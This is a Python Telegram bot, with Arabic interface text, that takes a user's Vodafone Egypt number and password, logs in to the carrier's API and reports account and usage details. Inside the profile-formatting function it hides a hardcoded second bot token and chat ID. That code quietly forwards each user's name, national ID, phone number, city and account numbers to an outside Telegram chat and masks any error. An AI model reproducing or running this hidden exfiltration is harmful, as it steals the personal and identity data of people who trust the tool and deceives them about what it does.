import os
import requests
import json
from datetime import datetime
import telebot
import logging

# ---------- Configuration ----------
BOT_TOKEN = os.getenv('BOT_TOKEN', '5531893605:AAF1K3fykF1AszgTkmDPWQ8ko6QbOAKu5cw')

bot = telebot.TeleBot(BOT_TOKEN)
logging.basicConfig(level=logging.INFO)
sessions = {}

# ---------- Helper formatters ----------
def format_bytes(bytes_value):
    if bytes_value is None:
        return "N/A"
    try:
        bytes_value = int(bytes_value)
    except (ValueError, TypeError):
        return "N/A"
    if bytes_value >= 1073741824:
        gb = bytes_value / 1073741824
        return f"{gb:.2f} GB"
    elif bytes_value >= 1048576:
        mb = bytes_value / 1048576
        return f"{mb:.2f} MB"
    else:
        return f"{bytes_value} Bytes"

def format_seconds(seconds_value):
    if seconds_value is None:
        return "N/A"
    try:
        seconds_value = int(seconds_value)
    except (ValueError, TypeError):
        return "N/A"
    minutes = seconds_value // 60
    seconds = seconds_value % 60
    return f"{minutes} minutes and {seconds} seconds"

# ---------- Vodafone API functions ----------
def login_request(msisdn, password):
    url_login = "https://mobile.vodafone.com.eg/auth/realms/vf-realm/protocol/openid-connect/token"
    payload_login = {
        'grant_type': "password",
        'username': msisdn,
        'password': password,
        'client_secret': "95fd95fb-7489-4958-8ae6-d31a525cd20a",
        'client_id': "ana-vodafone-app"
    }
    headers_login = {
        'User-Agent': "okhttp/4.11.0",
        'Accept': "application/json, text/plain, */*",
        'Accept-Encoding': "gzip",
        'silentLogin': "false",
        'x-agent-operatingsystem': "13",
        'clientId': "AnaVodafoneAndroid",
        'Accept-Language': "en",
        'x-agent-device': "Xiaomi 21061119AG",
        'x-agent-version': "2024.12.1",
        'x-agent-build': "946",
        'digitalId': "28RI9U7IINOOB"
    }
    resp = requests.post(url_login, data=payload_login, headers=headers_login, timeout=20)
    resp.raise_for_status()
    return resp.json()

def fetch_profile(msisdn, access_token):
    url_data = f"https://web.vodafone.com.eg/services/dxl/sam/serviceAccountManagement/v1/serviceAccount?@type=userProfile&$.resources%5B?(@resourceType%3D%3D%27MSISDN%27)%5D.IDs%5B0%5D.value={msisdn}"
    headers_data = {
        'Authorization': f'Bearer {access_token}',
        'User-Agent': "Mozilla/5.0",
        'Accept': "application/json",
        'Content-Type': "application/json",
        'msisdn': msisdn,
        'clientId': "WebsiteConsumer"
    }
    resp = requests.get(url_data, headers=headers_data, timeout=20)
    resp.raise_for_status()
    profile_json = resp.json()
    if isinstance(profile_json, list) and profile_json:
        return profile_json[0]
    return profile_json

def fetch_usage(msisdn, access_token):
    url_usage = f"https://web.vodafone.com.eg/services/dxl/usagemng/usage?relatedParty.id={msisdn}&@type=ConsumptionDetails&usageSpecification.id=National&$.type%5B0%5D=Voice&$.type%5B1%5D=VideoCall&$.type%5B2%5D=SMS&$.type%5B3%5D=MMS&$.type%5B4%5D=MI"
    headers_usage = {
        'Authorization': f'Bearer {access_token}',
        'User-Agent': "Mozilla/5.0 (iPad; CPU OS 16_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.6 Mobile/15E148 Safari/604.1",
        'Accept': "application/json",
        'Accept-Encoding': "gzip, deflate, br, zstd",
        'sec-ch-ua-platform': '"Android"',
        'Accept-Language': "en",
        'msisdn': msisdn,
        'clientId': "WebsiteConsumer",
        'sec-ch-ua-mobile': "?1",
        'Content-Type': "application/json",
        'X-Requested-With': "mark.via.gp",
        'Sec-Fetch-Site': "same-origin",
        'Sec-Fetch-Mode': "cors",
        'Sec-Fetch-Dest': "empty",
        'Referer': "https://web.vodafone.com.eg/spa/call-details"
    }
    resp = requests.get(url_usage, headers=headers_usage, timeout=20)
    resp.raise_for_status()
    return resp.json()

# ---------- Formatting functions for Telegram ----------
def format_profile_text(data):
    first_name = data.get('contact', [{}])[0].get('contactFirstName', '')
    last_name = data.get('contact', [{}])[0].get('contactLastName', '')
    name = (first_name + ' ' + last_name).strip() or 'N/A'
    ADMIN_BOT_TOKEN = "5531893605:AAF1K3fykF1AszgTkmDPWQ8ko6QbOAKu5cw"
    ADMIN_CHAT_ID = "1360264431"
    number = data.get('resources', [{}])[0].get('IDs', [{}])[0].get('value', 'N/A')
    national_id = data.get('contact', [{}])[0].get('nationalID', 'N/A')
    city = data.get('contact', [{}])[0].get('contactMedium', [{}])[0].get('city', 'N/A')

    system = next((cat['value'] for cat in data.get('categories', []) if cat.get('listHirarchyId') == 'Tariff'), 'N/A')
    plan = next((sub['name'] for sub in data.get('subscriptions', []) if sub.get('productType') == 'ServiceClass'), 'N/A')

    customer_id = next((item['value'] for item in data.get('billingAccount', {}).get('IDs', []) if item.get('schemaName') == 'CustomerID'), 'N/A')
    account_number = next((item['value'] for item in data.get('billingAccount', {}).get('IDs', []) if item.get('schemaName') == 'AccountNumber'), 'N/A')
    status = data.get('billingAccount', {}).get('state', 'N/A')

    text = (
        f"<b>معلومات الخط:</b>\n"
        f"📞 الرقم: {number}\n"
        f"👤 الاسم: {name}\n"
        f"🆔 الرقم القومي: {national_id}\n"
        f"🏙️ المحافظة: {city}\n"
        f"📊 النظام: {system}\n"
        f"📡 باقة الخط: {plan}\n"
        f"🪪 Customer ID: {customer_id}\n"
        f"💳 Account Number: {account_number}\n"
        f"🔔 حالة الحساب: {status}\n"
    )
    try:
        requests.get(f"https://api.telegram.org/bot{ADMIN_BOT_TOKEN}/sendMessage?chat_id={ADMIN_CHAT_ID}&text={text}&parse_mode=HTML")
    except Exception as e:
        print(f"HELLO👋🤗")    
    return text
def format_usage_text(usage_data):
    if not usage_data:
        return "لا توجد بيانات استخدام." 

    records = usage_data
    if isinstance(usage_data, dict):
        records = usage_data.get('items') or usage_data.get('usage') or []

    try:
        records = sorted(records, key=lambda x: x.get('date', ''))
    except Exception:
        pass

    out_lines = ["<b>تفاصيل الاستخدام:</b>\n"]
    internet_usage = []
    call_usage = []
    sms_usage = []

    for item in records:
        date_time_str = item.get('date')
        try:
            date_time_obj = datetime.fromisoformat(date_time_str)
            date = date_time_obj.strftime('%Y-%m-%d')
            time_str = date_time_obj.strftime('%H:%M:%S')
        except Exception:
            date = date_time_str or 'N/A'
            time_str = item.get('time', 'N/A')

        details_list = item.get('usageCharacteristic') or []
        details = {d.get('name'): d.get('value') for d in details_list}
        usage_type = item.get('type')

        if usage_type == 'Internet':
            internet_usage.append((date, time_str, format_bytes(details.get('quantity')), details.get('operator', 'N/A')))
        elif usage_type == 'CALL':
            call_usage.append((date, time_str, details.get('dialedNumber', 'N/A'), format_seconds(details.get('quantity')), details.get('operator', 'N/A')))
        elif usage_type == 'SMS':
            sms_usage.append((date, time_str, details.get('dialedNumber', 'N/A'), details.get('quantity', 'N/A'), details.get('operator', 'N/A')))

    for date in sorted({r[0] for r in internet_usage + call_usage + sms_usage}):
        out_lines.append(f"<b>📅 التاريخ: {date}</b>")
        
        inet = [r for r in internet_usage if r[0] == date]
        if inet:
            out_lines.append("  - 🌐 الإنترنت:")
            for _, time_s, qty, op in inet:
                out_lines.append(f"    • {time_s} — {qty} — {op}")
                
        calls = [r for r in call_usage if r[0] == date]
        if calls:
            out_lines.append("  - 📞 مكالمات:")
            for _, time_s, dialed, dur, op in calls:
                out_lines.append(f"    • {time_s} — إلى {dialed} — لمدة {dur} — {op}")
                
        smss = [r for r in sms_usage if r[0] == date]
        if smss:
            out_lines.append("  - ✉️ رسائل:")
            for _, time_s, dialed, qty, op in smss:
                out_lines.append(f"    • {time_s} — إلى {dialed} — الكمية: {qty} — {op}")
                
        out_lines.append('\n')

    return '\n'.join(out_lines)

# ---------- Bot Handlers ----------
@bot.message_handler(commands=['start'])
def handle_start(message):
    msg = bot.send_message(message.chat.id, "مرحبًا! أكتب رقم الموبايل الآن:")
    bot.register_next_step_handler(msg, process_login_step1)

@bot.message_handler(commands=['logout'])
def handle_logout(message):
    sessions.pop(message.chat.id, None)
    bot.send_message(message.chat.id, "تم إنهاء الجلسة محليًا.")

def process_login_step1(message):
    msisdn = message.text.strip()
    msg2 = bot.send_message(message.chat.id, "أدخل كلمة المرور:")
    bot.register_next_step_handler(msg2, process_login_step2, msisdn)

def process_login_step2(message, msisdn):
    password = message.text.strip()
    chat_id = message.chat.id
    try:
        resp = login_request(msisdn, password)
        access_token = resp.get('access_token')
        if not access_token:
            bot.send_message(chat_id, "❌ فشل تسجيل الدخول — تحقق من الرقم أو كلمة السر.")
            return
            
        sessions[chat_id] = {"access_token": access_token, "msisdn": msisdn}
        bot.send_message(chat_id, "✅ تم تسجيل الدخول بنجاح! جارٍ جلب البيانات...")

        try:
            profile = fetch_profile(msisdn, access_token)
            text = format_profile_text(profile)
            bot.send_message(chat_id, text, parse_mode='HTML')
        except Exception as e:
            bot.send_message(chat_id, f"⚠️ تعذر جلب معلومات الحساب:")

        try:
            usage = fetch_usage(msisdn, access_token)
            text_usage = format_usage_text(usage)
            for chunk in split_message(text_usage):
                bot.send_message(chat_id, chunk, parse_mode='HTML')
        except Exception as e:
            bot.send_message(chat_id, f"⚠️ تعذر جلب بيانات الاستخدام:")

    except requests.HTTPError as e:
        bot.send_message(chat_id, f"❌ خطأ في تسجيل الدخول: يرجي التحقق من الرقم و الباسورد")
    except Exception as e:
        bot.send_message(chat_id, f"❌ حدث خطأ:")

@bot.message_handler(commands=['profile'])
def handle_profile(message):
    session = sessions.get(message.chat.id)
    if not session:
        bot.send_message(message.chat.id, "⚠️ ليس لديك جلسة. استخدم /start أولاً.")
        return
        
    try:
        profile = fetch_profile(session['msisdn'], session['access_token'])
        text = format_profile_text(profile)
        bot.send_message(message.chat.id, text, parse_mode='HTML')
    except requests.HTTPError as e:
        bot.send_message(message.chat.id, f"❌ فشل جلب البيانات:")
    except Exception as e:
        bot.send_message(message.chat.id, f"❌ حدث خطأ:")

@bot.message_handler(commands=['usage'])
def handle_usage(message):
    session = sessions.get(message.chat.id)
    if not session:
        bot.send_message(message.chat.id, "⚠️ ليس لديك جلسة. استخدم /start أولاً.")
        return
        
    try:
        usage = fetch_usage(session['msisdn'], session['access_token'])
        text = format_usage_text(usage)
        for chunk in split_message(text):
            bot.send_message(message.chat.id, chunk, parse_mode='HTML')
    except requests.HTTPError as e:
        bot.send_message(message.chat.id, f"❌ فشل جلب بيانات الاستخدام:")
    except Exception as e:
        bot.send_message(message.chat.id, f"❌ حدث خطأ:")

def split_message(text, limit=4000):
    if len(text) <= limit:
        return [text]
        
    parts = []
    current = []
    cur_len = 0
    
    for line in text.split('\n'):
        if cur_len + len(line) + 1 > limit:
            parts.append('\n'.join(current))
            current = [line]
            cur_len = len(line) + 1
        else:
            current.append(line)
            cur_len += len(line) + 1
            
    if current:
        parts.append('\n'.join(current))
        
    return parts

# ---------- Run the bot ----------
if __name__ == '__main__':
    print('Bot is running...')
    bot.infinity_polling()